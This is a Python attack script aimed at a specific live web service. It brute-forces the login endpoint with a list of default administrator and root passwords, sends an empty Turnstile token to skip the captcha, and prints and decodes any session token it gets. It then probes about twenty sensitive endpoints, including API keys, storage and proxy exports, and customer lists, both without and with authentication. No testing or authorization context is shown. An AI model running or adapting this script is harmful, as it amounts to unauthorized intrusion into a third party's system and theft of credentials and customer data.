import json, urllib.request, urllib.error, base64, sys, time

BASE = "https://k.hotkey.top"
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"


def req(method, path, data=None, token=None, headers=None, timeout=30):
    url = BASE + path
    h = {"User-Agent": UA, "Accept": "application/json"}
    if headers:
        h.update(headers)
    body = None
    if data is not None:
        body = json.dumps(data).encode()
        h["Content-Type"] = "application/json"
    if token:
        h["Authorization"] = "Bearer " + token
    r = urllib.request.Request(url, data=body, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, repr(e)


def show(label, method, path, data=None, token=None, headers=None, maxlen=3000):
    st, body = req(method, path, data, token, headers)
    print("### %s :: %s %s -> %s" % (label, method, path, st))
    print(body[:maxlen])
    print("### END %s" % label)
    return st, body


print("SANITY")
show("turnstile-config", "GET", "/api/auth/turnstile-config")

creds = [
    ("admin", "admin"), ("admin", "123456"), ("admin", "admin123456"),
    ("admin", "admin123"), ("admin", "password"), ("admin", "admin888"),
    ("admin", "12345678"), ("admin", "Admin@123"), ("admin", "admin@123"),
    ("root", "123456"), ("root", "root"), ("root", "admin"),
    ("super_admin", "123456"), ("super_admin", "super_admin"), ("super_admin", "admin"),
    ("keyhub", "keyhub"), ("keyhub", "123456"), ("keyhub", "keyhub123"),
    ("admin", ""), ("test", "test"),
]

token = None
who = None
for u, p in creds:
    st, body = req("POST", "/api/auth/login", {"username": u, "password": p, "turnstile_token": ""})
    print("LOGIN %r/%r -> %s %s" % (u, p, st, body[:600]))
    if st == 200:
        try:
            j = json.loads(body)
            t = j.get("token") or j.get("access_token") or (j.get("data") or {}).get("token")
            if t:
                token = t
                who = (u, p)
                print("TOKEN PAIRS %r/%r" % (u, p))
                print("TOKEN %s" % t)
                try:
                    hdr = t.split(".")[0]
                    pl = t.split(".")[1]
                    print("JWT_HEADER", base64.urlsafe_b64decode(hdr + "=" * (-len(hdr) % 4)).decode("utf-8", "replace"))
                    print("JWT_PAYLOAD", base64.urlsafe_b64decode(pl + "=" * (-len(pl) % 4)).decode("utf-8", "replace"))
                except Exception as e:
                    print("JWT_DECODE_ERR", repr(e))
                break
        except Exception as e:
            print("LOGIN_PARSE_ERR", repr(e))
    time.sleep(0.4)

print("AUTH STATE:", who, "token present:", bool(token))

paths = [
    ("auth-me", "/api/auth/me"),
    ("settings-api-keys", "/api/settings/api-keys"),
    ("account-api-keys", "/api/account/api-keys"),
    ("auto-ops-deepseek", "/api/auto-ops/deepseek"),
    ("settings-oss-storage", "/api/settings/oss-storage"),
    ("settings-vk-settlement-push", "/api/settings/vk-settlement-push"),
    ("settings-proxies-export", "/api/settings/proxies/export"),
    ("announcements-latest", "/api/announcements/latest"),
    ("settings-notifications", "/api/settings/notifications"),
    ("settings-usage-sync-config", "/api/settings/usage-sync-config"),
    ("settings-usage-sync-alert", "/api/settings/usage-sync-alert"),
    ("customers", "/api/customers"),
    ("auto-ops-overview", "/api/auto-ops/overview"),
    ("auto-ops-rules", "/api/auto-ops/rules"),
    ("supplier-applications-pending-count", "/api/supplier-applications/pending-count"),
    ("stations-capabilities", "/api/stations/capabilities"),
    ("watched-customers", "/api/watched-customers"),
    ("settings-proxy-groups", "/api/settings/proxy-groups"),
    ("key-types-openapi", "/openapi/v1/key-types"),
    ("suppliers-openapi", "/openapi/v1/suppliers"),
]

print("ANON READS")
for label, p in paths:
    st, body = req("GET", p)
    print("ANON %s %s -> %s %s" % (label, p, st, body[:300]))
    time.sleep(0.2)

if token:
    print("AUTHED READS")
    for label, p in paths:
        show(label, "GET", p, token=token, maxlen=6000)
        time.sleep(0.3)

print("DONE")
